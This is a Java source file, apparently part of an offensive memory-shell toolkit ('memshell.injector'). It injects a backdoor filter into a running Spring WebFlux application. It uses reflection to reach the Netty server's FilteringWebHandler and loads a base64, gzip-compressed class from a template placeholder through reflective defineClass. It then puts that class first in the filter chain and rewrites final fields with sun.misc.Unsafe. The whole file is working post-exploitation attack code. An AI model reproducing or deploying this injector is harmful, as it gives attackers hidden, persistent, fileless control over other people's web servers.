package com.reajason.javaweb.memshell.injector.springwebflux;

import org.springframework.web.server.WebFilter;
import org.springframework.web.server.handler.DefaultWebFilterChain;
import org.springframework.web.server.handler.FilteringWebHandler;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.util.ArrayList;
import java.util.List;
import java.util.Set;
import java.util.zip.GZIPInputStream;

/**
 * @author ReaJason
 * @since 2024/12/24
 */
public class SpringWebFluxWebFilterInjector {

    public String getClassName() {
        return "{{className}}";
    }

    public String getBase64String() throws IOException {
        return "{{base64Str}}";
    }

    public SpringWebFluxWebFilterInjector() {
        try {
            FilteringWebHandler webHandler = getWebHandler();
            Object filter = getShell(webHandler);
            inject(webHandler, filter);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    public FilteringWebHandler getWebHandler() throws Exception {
        Set<Thread> threads = Thread.getAllStackTraces().keySet();
        for (Thread thread : threads) {
            if (thread.getClass().getName().contains("NettyWebServer")) {
                Object nettyWebServer = getFieldValue(thread, "this$0");
                // Spring Boot 2.3+ 的字段名是 handler，2.0 ~ 2.2 是 handlerAdapter
                Object reactorHttpHandlerAdapter = getFieldValue(nettyWebServer, "handler", "handlerAdapter");
                Object httpHandler = getFieldValue(reactorHttpHandlerAdapter, "httpHandler");
                // Boot 2.0 ~ 2.2 的 HttpHandler 是 ServerManager（字段 handler），
                // 2.3+ 是 DelayedInitializationHttpHandler（字段 delegate），
                // 再往下才是 HttpWebHandlerAdapter / ExceptionHandlingWebHandler / FilteringWebHandler
                return (FilteringWebHandler) findWebHandler(httpHandler, "FilteringWebHandler");
            }
        }
        return null;
    }

    private Object findWebHandler(Object handler, String className) throws Exception {
        while (handler != null) {
            if (handler.getClass().getName().contains(className)) {
                return handler;
            }
            try {
                handler = getFieldValue(handler, "delegate", "handler");
            } catch (NoSuchFieldException e) {
                return null;
            }
        }
        return null;
    }

    @SuppressWarnings("all")
    private Object getShell(Object context) throws Exception {
        ClassLoader classLoader = context.getClass().getClassLoader();
        try {
            return classLoader.loadClass(getClassName()).newInstance();
        } catch (Exception e) {
            byte[] clazzByte = gzipDecompress(java.util.Base64.getDecoder().decode(getBase64String()));
            Method defineClass = ClassLoader.class.getDeclaredMethod("defineClass", byte[].class, int.class, int.class);
            defineClass.setAccessible(true);
            Class<?> clazz = (Class<?>) defineClass.invoke(classLoader, clazzByte, 0, clazzByte.length);
            return clazz.newInstance();
        }
    }

    public void inject(FilteringWebHandler webHandler, Object filter) throws Exception {
        // Spring 5.1+ 的 FilteringWebHandler 持有 DefaultWebFilterChain（chain），
        // 5.0 只有 WebFilter[]（filters）
        Object chain = getFieldValueOrNull(webHandler, "chain");
        if (chain instanceof DefaultWebFilterChain) {
            DefaultWebFilterChain defaultWebFilterChain = (DefaultWebFilterChain) chain;
            List<WebFilter> filters = new ArrayList<>(defaultWebFilterChain.getFilters());
            if (containsFilter(filters)) {
                return;
            }
            filters.add(0, ((WebFilter) filter));
            DefaultWebFilterChain newChain = new DefaultWebFilterChain(defaultWebFilterChain.getHandler(), filters);
            setFinalField(webHandler, "chain", newChain);
        } else {
            WebFilter[] filters = (WebFilter[]) getFieldValue(webHandler, "filters");
            List<WebFilter> filterList = new ArrayList<>(java.util.Arrays.asList(filters));
            if (containsFilter(filterList)) {
                return;
            }
            WebFilter[] newFilters = new WebFilter[filters.length + 1];
            newFilters[0] = (WebFilter) filter;
            System.arraycopy(filters, 0, newFilters, 1, filters.length);
            setFinalField(webHandler, "filters", newFilters);
        }
        System.out.println("filter inject successful");
    }

    private boolean containsFilter(List<WebFilter> filters) {
        for (WebFilter webFilter : filters) {
            if (webFilter.getClass().getName().equals(getClassName())) {
                System.out.println("filter already injected");
                return true;
            }
        }
        return false;
    }

    private Object getFieldValueOrNull(Object obj, String name) {
        try {
            return getFieldValue(obj, name);
        } catch (Exception e) {
            return null;
        }
    }

    public void setFinalField(Object obj, String fieldName, Object value) throws Exception {
        Field field = getField(obj.getClass(), fieldName);
        Class<?> unsafeClass = Class.forName("sun.misc.Unsafe");
        java.lang.reflect.Field unsafeField = unsafeClass.getDeclaredField("theUnsafe");
        unsafeField.setAccessible(true);
        Object unsafe = unsafeField.get(null);
        Object offset = unsafe.getClass().getMethod("objectFieldOffset", Field.class).invoke(unsafe, field);
        unsafe.getClass().getMethod("putObject", Object.class, long.class, Object.class).invoke(unsafe, obj, offset, value);
    }

    private Field getField(Class<?> clazz, String fieldName) throws NoSuchFieldException {
        while (clazz != null && clazz != Object.class) {
            try {
                Field field = clazz.getDeclaredField(fieldName);
                field.setAccessible(true);
                return field;
            } catch (NoSuchFieldException e) {
                clazz = clazz.getSuperclass();
            }
        }
        throw new NoSuchFieldException(fieldName);
    }

    @SuppressWarnings("all")
    public static byte[] gzipDecompress(byte[] compressedData) throws IOException {
        try (ByteArrayOutputStream out = new ByteArrayOutputStream();
             GZIPInputStream gzipInputStream = new GZIPInputStream(new ByteArrayInputStream(compressedData))) {
            byte[] buffer = new byte[4096];
            int n;
            while ((n = gzipInputStream.read(buffer)) > 0) {
                out.write(buffer, 0, n);
            }
            return out.toByteArray();
        }
    }

    @SuppressWarnings("all")
    public static Object getFieldValue(Object obj, String... names) throws Exception {
        Class<?> clazz = obj.getClass();
        while (clazz != Object.class) {
            for (String name : names) {
                try {
                    Field field = clazz.getDeclaredField(name);
                    field.setAccessible(true);
                    return field.get(obj);
                } catch (NoSuchFieldException ignored) {
                }
            }
            clazz = clazz.getSuperclass();
        }
        throw new NoSuchFieldException(obj.getClass().getName() + " Field not found: " + java.util.Arrays.toString(names));
    }
}
